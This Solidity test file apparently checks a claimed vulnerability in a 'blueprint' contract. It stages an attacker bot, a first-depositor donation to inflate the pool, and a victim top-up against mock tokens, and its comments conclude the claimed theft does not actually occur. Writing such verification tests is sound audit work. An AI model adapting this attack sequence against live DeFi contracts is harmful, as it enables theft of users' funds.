// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";
import "../MockERC20.sol";

contract AttackerBot_9103_L06b2b3_r4 {
    constructor(address token, address spender) {
        MockERC20(token).approve(spender, type(uint256).max);
    }

    function exec(address target, bytes calldata data) external {
        (bool ok, bytes memory ret) = target.call(data);
        if (!ok) {
            assembly {
                revert(add(ret, 32), mload(ret))
            }
        }
    }
}

contract Exploit_9103_L06b2b3_r4 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);

        address victim = address(0xB0B);
        _victim(victim);
        _protocol(address(blueprint));

        // Normal admin setup
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 100e18);

        // Attacker bot approves in its constructor (deployer = test contract, not attacker)
        AttackerBot_9103_L06b2b3_r4 bot = new AttackerBot_9103_L06b2b3_r4(address(mockToken), address(blueprint));
        address attacker = address(bot);
        _attacker(attacker);

        mockToken.mint(attacker, 300e18);
        mockToken.mint(victim, 100e18);

        vm.prank(victim);
        mockToken.approve(address(blueprint), type(uint256).max);

        // Step 1: attacker is first depositor with 1 wei
        bot.exec(address(blueprint), abi.encodeCall(blueprint.userTopUp, (address(mockToken), 1)));

        // Step 2: attacker donates to inflate pool balance
        bot.exec(
            address(mockToken),
            abi.encodeCall(mockToken.transfer, (blueprint.feeCollectionWalletAddress(), 100e18))
        );

        // Step 3: victim tops up 100e18
        vm.prank(victim);
        blueprint.userTopUp(address(mockToken), 100e18);

        // Step 4: attacker attempts to extract victim's funds via createAgentWithToken
        uint256 attackerBefore = mockToken.balanceOf(attacker);
        bot.exec(
            address(blueprint),
            abi.encodeCall(
                blueprint.createAgentWithToken,
                (bytes32(uint256(1)), "base64Proposal", address(0), "serverURL", address(mockToken))
            )
        );
        uint256 attackerAfter = mockToken.balanceOf(attacker);

        // Claimed harm: attacker should profit from victim's top-up.
        // Reality: userTopUpMp is never consulted for payment; attacker paid from own balance.
        assertGt(attackerAfter, attackerBefore, "attacker did not profit from victim top-up");
    }
}
